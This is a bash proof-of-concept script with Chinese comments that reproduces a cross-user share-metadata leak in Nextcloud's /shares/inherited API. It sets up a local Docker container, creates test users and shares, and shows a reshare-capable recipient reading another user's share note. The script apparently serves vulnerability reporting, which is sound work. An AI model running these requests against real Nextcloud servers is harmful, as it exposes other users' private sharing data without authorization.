#!/usr/bin/env bash
# Nextcloud /shares/inherited 跨用户分享图泄露 —— 一键复现
#
# 用法（在你自己的宿主机上）：
#   bash nextcloud-repro.sh
#
# 需要：docker。脚本会起一个临时容器、建四个账号、建目录和分享、跑四条请求、
# 打印每一步的真实响应，最后停掉容器。全程约 2 分钟。
# 每一步的输出都带命令原文，可以直接截图作为报告附件。

set -uo pipefail
PORT="${PORT:-18099}"
NAME="nc-repro-$$"
B="http://127.0.0.1:${PORT}"
PASS_PREFIX='Pass-'  # 与报告和图里一致：Pass-alice-123!

cleanup() {
  echo
  echo "--- 清理容器 $NAME"
  docker rm -f "$NAME" >/dev/null 2>&1
}
trap cleanup EXIT

echo "=== 起容器（nextcloud:apache，sqlite）"
docker run -d --name "$NAME" -p "${PORT}:80" nextcloud:apache >/dev/null || {
  echo "容器起不来，检查 docker 与端口 ${PORT}"; exit 1; }

printf '等待初始化'
for i in $(seq 1 60); do
  if curl -fsS "${B}/status.php" >/dev/null 2>&1; then echo " ok"; break; fi
  printf '.'; sleep 2
done

echo
echo "=== 安装"
docker exec -u www-data "$NAME" php occ maintenance:install \
  --database sqlite --admin-user admin --admin-pass 'Adminpass123x' \
  --data-dir /var/www/html/data >/dev/null 2>&1 && echo "installed"

echo
echo "=== 建四个账号"
for u in alice bob carol dave; do
  docker exec -u www-data -e "OC_PASS=${PASS_PREFIX}${u}-123!" "$NAME" \
    php occ user:add --password-from-env "$u" >/dev/null 2>&1 && echo "  created $u"
done

AUTH_A="alice:${PASS_PREFIX}alice-123!"
AUTH_B="bob:${PASS_PREFIX}bob-123!"
AUTH_C="carol:${PASS_PREFIX}carol-123!"
AUTH_D="dave:${PASS_PREFIX}dave-123!"
OCS=(-H 'OCS-APIRequest: true' -H 'Accept: application/json')

echo
echo "=== 1. alice 建目录 /A、/A/C"
echo "\$ curl -u '${AUTH_A}' -X MKCOL \"\$B/remote.php/dav/files/alice/A\""
curl -s -o /dev/null -w '  -> %{http_code}\n' -u "$AUTH_A" -X MKCOL "$B/remote.php/dav/files/alice/A"
echo "\$ curl -u '${AUTH_A}' -X MKCOL \"\$B/remote.php/dav/files/alice/A/C\""
curl -s -o /dev/null -w '  -> %{http_code}\n' -u "$AUTH_A" -X MKCOL "$B/remote.php/dav/files/alice/A/C"

echo
echo "=== 2. alice 把 /A/C 分享给 bob（permissions=17，必须带 SHARE 位）"
echo "\$ curl -u '${AUTH_A}' ${OCS[*]} -X POST .../shares -d 'path=/A/C&shareType=0&shareWith=bob&permissions=17'"
SH1=$(curl -s -u "$AUTH_A" "${OCS[@]}" -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A/C&shareType=0&shareWith=bob&permissions=17')
echo "$SH1" | head -c 200; echo

echo
echo "=== 3. alice 把 /A 分享给 carol（带 note 作为 marker，这条是被泄露的对象）"
echo "\$ curl -u '${AUTH_A}' ${OCS[*]} -X POST .../shares -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-budget'"
SH2=$(curl -s -u "$AUTH_A" "${OCS[@]}" -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-budget')
echo "$SH2" | head -c 250; echo
SID2=$(echo "$SH2" | sed -n 's/.*"id":"\([0-9]*\)".*/\1/p' | head -1)

echo
echo "=== 4. bob 直接列 /A（对照组：他没有 /A，应当 404）"
echo "\$ curl -u '${AUTH_B}' ${OCS[*]} \".../shares?path=/A\""
curl -s -w '\n  -> HTTP %{http_code}\n' -u "$AUTH_B" "${OCS[@]}" \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares?path=/A"

echo
echo "=== 5. bob 调 inherited?path=/C（核心：应 200 并返回 carol 那条）"
echo "\$ curl -u '${AUTH_B}' ${OCS[*]} \".../shares/inherited?path=/C\""
curl -s -w '\n  -> HTTP %{http_code}\n' -u "$AUTH_B" "${OCS[@]}" \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"

echo
echo "=== 6. 排除缓存：删掉 carol 那条分享，重放第 5 步（应返回空）"
echo "\$ curl -u '${AUTH_A}' ${OCS[*]} -X DELETE .../shares/${SID2}"
curl -s -o /dev/null -w '  -> %{http_code}\n' -u "$AUTH_A" "${OCS[@]}" \
  -X DELETE "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/${SID2}"
echo "\$ 重放第 5 步"
curl -s -w '\n  -> HTTP %{http_code}\n' -u "$AUTH_B" "${OCS[@]}" \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"

echo
echo "=== 7. 重建同一条分享但换 note（应重新出现且 note 是新值，证明数据来自分享行）"
curl -s -o /dev/null -u "$AUTH_A" "${OCS[@]}" -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-RESTORED'
curl -s -u "$AUTH_B" "${OCS[@]}" "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C" \
  | grep -o '"note":"[^"]*"' | head -3

echo
echo "=== 8. 对照：只读接收者打不了（dave 只有 permissions=1）"
curl -s -o /dev/null -u "$AUTH_A" "${OCS[@]}" -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A/C&shareType=0&shareWith=dave&permissions=1'
echo "\$ curl -u '${AUTH_D}' ${OCS[*]} \".../shares/inherited?path=/C\""
curl -s -w '\n  -> HTTP %{http_code}\n' -u "$AUTH_D" "${OCS[@]}" \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"

echo
echo "=== 完成。上面每一步的「\$ 命令」加「-> 响应」都可以直接截图。"
